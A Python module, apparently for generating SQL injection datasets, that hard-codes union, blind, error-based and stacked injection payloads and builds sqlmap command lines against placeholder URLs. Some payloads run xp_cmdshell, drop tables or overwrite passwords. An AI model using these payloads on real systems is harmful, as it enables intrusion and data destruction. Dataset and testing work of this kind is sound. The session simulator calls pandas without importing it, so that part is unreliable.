"""
SQLMap Attack Simulator

This module provides functionality to simulate SQL injection attacks using SQLMap
or SQLMap-like patterns for dataset generation and testing purposes.

The simulator can generate various types of SQL injection payloads including:
- Union-based injections
- Boolean-based blind injections
- Time-based blind injections
- Error-based injections
- Stacked queries

Classes:
    SQLMapSimulator: Main class for generating SQL injection attack patterns
    SQLInjectionPayload: Data class for individual SQL injection payloads
"""

import random
import time
import subprocess
import json
import logging
from datetime import datetime
from typing import List, Dict, Optional, Tuple
from dataclasses import dataclass
from pathlib import Path


@dataclass
class SQLInjectionPayload:
    """
    Data class representing a SQL injection payload.
    
    Attributes:
        payload: The actual SQL injection string
        attack_type: Type of SQL injection (union, boolean, time, error, stacked)
        target_parameter: The parameter being targeted
        success_indicators: List of strings that indicate successful injection
        time_delay: Expected time delay for time-based attacks (seconds)
        risk_level: Risk level (1-5)
        description: Human-readable description of the attack
    """
    payload: str
    attack_type: str
    target_parameter: str
    success_indicators: List[str]
    time_delay: Optional[float] = None
    risk_level: int = 3
    description: str = ""


class SQLMapSimulator:
    """
    SQLMap Attack Simulator for generating SQL injection attack datasets.
    
    This class simulates various SQL injection techniques without actually
    performing attacks. It generates payloads that could be used by SQLMap
    or similar tools for penetration testing and dataset creation.
    """
    
    def __init__(self, config: Optional[Dict] = None):
        """
        Initialize the SQLMap simulator.
        
        Args:
            config: Configuration dictionary for the simulator
        """
        self.config = config or {}
        self.logger = logging.getLogger(__name__)
        
        # SQLMap path configuration
        self.sqlmap_path = self.config.get('sqlmap_path', '/usr/local/bin/sqlmap')
        self.default_params = self.config.get('default_params', ['--batch', '--random-agent'])
        
        # Payload templates for different injection types
        self.union_payloads = [
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT 1,2,3--",
            "' UNION SELECT user(),database(),version()--",
            "' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--",
            "' UNION ALL SELECT NULL,NULL,NULL,NULL--",
        ]
        
        self.boolean_payloads = [
            "' AND 1=1--",
            "' AND 1=2--", 
            "' OR 1=1--",
            "' AND (SELECT COUNT(*) FROM users)>0--",
            "' AND ASCII(SUBSTRING((SELECT user()),1,1))>64--",
        ]
        
        self.time_payloads = [
            "'; WAITFOR DELAY '00:00:05'--",
            "' AND (SELECT SLEEP(5))--",
            "'; SELECT pg_sleep(5)--",
            "' OR (SELECT COUNT(*) FROM (SELECT SLEEP(5))temp)--",
            "'; BENCHMARK(5000000,MD5('test'))--",
        ]
        
        self.error_payloads = [
            "' AND EXTRACTVALUE(NULL, CONCAT(0x7e, (SELECT version()), 0x7e))--",
            "' AND (SELECT COUNT(*) FROM (SELECT FLOOR(RAND()*2)x FROM users GROUP BY x)y)--",
            "' AND UPDATEXML(NULL, CONCAT(0x7e, (SELECT user()), 0x7e), NULL)--",
            "'; EXEC master..xp_cmdshell('dir')--",
        ]
        
        self.stacked_payloads = [
            "'; INSERT INTO users (username,password) VALUES ('hacker','pwned')--",
            "'; DROP TABLE temp_table--",
            "'; CREATE TABLE test (id INT)--",
            "'; UPDATE users SET password='hacked' WHERE id=1--",
        ]
    
    def generate_payloads(self, target_urls: List[str], count: int = 100) -> List[SQLInjectionPayload]:
        """
        Generate a list of SQL injection payloads for the given target URLs.
        
        Args:
            target_urls: List of target URLs to generate payloads for
            count: Number of payloads to generate
            
        Returns:
            List of SQLInjectionPayload objects
        """
        payloads = []
        attack_types = ['union', 'boolean', 'time', 'error', 'stacked']
        
        for i in range(count):
            attack_type = random.choice(attack_types)
            target_url = random.choice(target_urls)
            
            # Extract parameters from URL
            parameters = self._extract_parameters(target_url)
            target_param = random.choice(parameters) if parameters else 'id'
            
            # Generate payload based on attack type
            if attack_type == 'union':
                payload_template = random.choice(self.union_payloads)
                success_indicators = ['UNION', 'SELECT', 'database', 'version']
                
            elif attack_type == 'boolean':
                payload_template = random.choice(self.boolean_payloads)
                success_indicators = ['true', 'false', 'different response']
                
            elif attack_type == 'time':
                payload_template = random.choice(self.time_payloads)
                success_indicators = ['delay', 'timeout', 'time difference']
                time_delay = random.uniform(3, 10)
                
            elif attack_type == 'error':
                payload_template = random.choice(self.error_payloads)
                success_indicators = ['error message', 'database error', 'SQL syntax']
                
            else:  # stacked
                payload_template = random.choice(self.stacked_payloads)
                success_indicators = ['command executed', 'table created', 'data modified']
            
            # Create payload object
            payload = SQLInjectionPayload(
                payload=payload_template,
                attack_type=attack_type,
                target_parameter=target_param,
                success_indicators=success_indicators,
                time_delay=time_delay if attack_type == 'time' else None,
                risk_level=random.randint(2, 5),
                description=f"{attack_type.title()}-based SQL injection on parameter '{target_param}'"
            )
            
            payloads.append(payload)
        
        return payloads
    
    def generate_sqlmap_commands(self, target_urls: List[str]) -> List[Dict]:
        """
        Generate SQLMap command templates for various attack scenarios.
        
        Args:
            target_urls: List of target URLs
            
        Returns:
            List of dictionaries containing SQLMap commands and metadata
        """
        commands = []
        
        # Common SQLMap techniques
        techniques = {
            'B': 'Boolean-based blind',
            'E': 'Error-based',
            'U': 'Union query-based',
            'S': 'Stacked queries',
            'T': 'Time-based blind',
        }
        
        # Risk and level combinations
        risk_levels = [1, 2, 3]
        levels = [1, 2, 3, 4, 5]
        
        for url in target_urls:
            for technique, description in techniques.items():
                for risk in risk_levels:
                    for level in levels:
                        cmd_parts = [
                            self.sqlmap_path,
                            f'--url="{url}"',
                            f'--technique={technique}',
                            f'--risk={risk}',
                            f'--level={level}',
                        ] + self.default_params
                        
                        command = {
                            'command': ' '.join(cmd_parts),
                            'technique': technique,
                            'description': description,
                            'risk': risk,
                            'level': level,
                            'target_url': url,
                            'expected_duration': self._estimate_duration(technique, level),
                        }
                        
                        commands.append(command)
        
        return commands
    
    def simulate_attack_session(self, target_url: str, duration_minutes: int = 30) -> Dict:
        """
        Simulate a complete SQLMap attack session with realistic timing and results.
        
        Args:
            target_url: Target URL for the simulation
            duration_minutes: Duration of the simulated attack session
            
        Returns:
            Dictionary containing session details and results
        """
        session_start = datetime.now()
        session_id = f"sqlmap_session_{int(time.time())}"
        
        # Simulate different phases of SQLMap attack
        phases = [
            {'name': 'url_analysis', 'duration': 0.1, 'success_rate': 0.9},
            {'name': 'parameter_detection', 'duration': 0.2, 'success_rate': 0.8},
            {'name': 'injection_point_testing', 'duration': 0.4, 'success_rate': 0.6},
            {'name': 'payload_execution', 'duration': 0.2, 'success_rate': 0.4},
            {'name': 'data_extraction', 'duration': 0.1, 'success_rate': 0.3},
        ]
        
        results = {
            'session_id': session_id,
            'target_url': target_url,
            'start_time': session_start.isoformat(),
            'duration_minutes': duration_minutes,
            'phases': [],
            'vulnerabilities_found': [],
            'extracted_data': {},
            'success': False,
        }
        
        elapsed_time = 0
        total_duration = duration_minutes * 60  # Convert to seconds
        
        for phase in phases:
            if elapsed_time >= total_duration:
                break
                
            phase_duration = phase['duration'] * total_duration
            phase_success = random.random() < phase['success_rate']
            
            phase_result = {
                'name': phase['name'],
                'duration_seconds': phase_duration,
                'success': phase_success,
                'details': self._generate_phase_details(phase['name'], phase_success),
            }
            
            results['phases'].append(phase_result)
            elapsed_time += phase_duration
            
            # If this phase failed, likely subsequent phases will too
            if not phase_success and phase['name'] in ['parameter_detection', 'injection_point_testing']:
                break
        
        # Determine overall success and generate appropriate results
        successful_phases = [p for p in results['phases'] if p['success']]
        if len(successful_phases) >= 3:  # At least 3 phases successful
            results['success'] = True
            results['vulnerabilities_found'] = self._generate_vulnerability_findings()
            results['extracted_data'] = self._generate_extracted_data()
        
        results['end_time'] = (session_start + 
                             pd.Timedelta(seconds=elapsed_time)).isoformat()
        
        return results
    
    def _extract_parameters(self, url: str) -> List[str]:
        """Extract parameter names from a URL."""
        try:
            from urllib.parse import urlparse, parse_qs
            parsed = urlparse(url)
            return list(parse_qs(parsed.query).keys())
        except Exception:
            return ['id', 'user', 'search', 'category']  # Default parameters
    
    def _estimate_duration(self, technique: str, level: int) -> int:
        """Estimate duration in seconds for a SQLMap technique/level combination."""
        base_duration = {
            'B': 300,  # Boolean-based: 5 minutes
            'E': 120,  # Error-based: 2 minutes  
            'U': 180,  # Union: 3 minutes
            'S': 240,  # Stacked: 4 minutes
            'T': 600,  # Time-based: 10 minutes
        }
        
        level_multiplier = level * 0.5
        return int(base_duration.get(technique, 300) * level_multiplier)
    
    def _generate_phase_details(self, phase_name: str, success: bool) -> Dict:
        """Generate realistic details for each attack phase."""
        if phase_name == 'url_analysis':
            return {
                'parameters_found': random.randint(1, 5),
                'forms_detected': random.randint(0, 3),
                'technologies': ['PHP', 'MySQL', 'Apache'],
            }
        elif phase_name == 'parameter_detection':
            return {
                'injectable_parameters': random.randint(0, 2) if success else 0,
                'tests_performed': random.randint(50, 200),
            }
        elif phase_name == 'injection_point_testing':
            return {
                'techniques_tested': ['B', 'E', 'U', 'S', 'T'],
                'successful_techniques': random.sample(['B', 'E', 'U'], 
                                                     random.randint(1, 3)) if success else [],
            }
        elif phase_name == 'payload_execution':
            return {
                'payloads_sent': random.randint(10, 50),
                'successful_payloads': random.randint(1, 10) if success else 0,
            }
        elif phase_name == 'data_extraction':
            return {
                'tables_found': random.randint(1, 10) if success else 0,
                'rows_extracted': random.randint(0, 1000) if success else 0,
            }
        
        return {}
    
    def _generate_vulnerability_findings(self) -> List[Dict]:
        """Generate realistic vulnerability findings."""
        vulnerabilities = [
            {
                'type': 'SQL Injection',
                'parameter': 'id',
                'technique': 'Boolean-based blind',
                'payload': "' AND 1=1--",
                'severity': 'High',
                'exploitable': True,
            },
            {
                'type': 'SQL Injection', 
                'parameter': 'search',
                'technique': 'Union query-based',
                'payload': "' UNION SELECT 1,2,3--",
                'severity': 'Critical',
                'exploitable': True,
            }
        ]
        
        return random.sample(vulnerabilities, random.randint(1, len(vulnerabilities)))
    
    def _generate_extracted_data(self) -> Dict:
        """Generate simulated extracted database data."""
        return {
            'databases': ['information_schema', 'mysql', 'test_db'],
            'tables': ['users', 'products', 'orders', 'admin'],
            'columns': {
                'users': ['id', 'username', 'password', 'email'],
                'products': ['id', 'name', 'price', 'category'],
            },
            'sample_data': {
                'users': [
                    {'id': 1, 'username': 'admin', 'email': 'admin@test.com'},
                    {'id': 2, 'username': 'user1', 'email': 'user1@test.com'},
                ],
            },
        }


def main():
    """
    Main function for running SQLMap simulator as a standalone script.
    """
    simulator = SQLMapSimulator()
    
    # Example usage
    target_urls = [
        "http://testsite.com/login.php?user=admin&pass=123",
        "http://testsite.com/search.php?q=test&category=all",
        "http://testsite.com/product.php?id=1",
    ]
    
    # Generate payloads
    payloads = simulator.generate_payloads(target_urls, count=50)
    print(f"Generated {len(payloads)} SQL injection payloads")
    
    # Generate SQLMap commands
    commands = simulator.generate_sqlmap_commands(target_urls)
    print(f"Generated {len(commands)} SQLMap commands")
    
    # Simulate attack session
    session = simulator.simulate_attack_session(target_urls[0])
    print(f"Simulated attack session: {session['session_id']}")


if __name__ == "__main__":
    main()
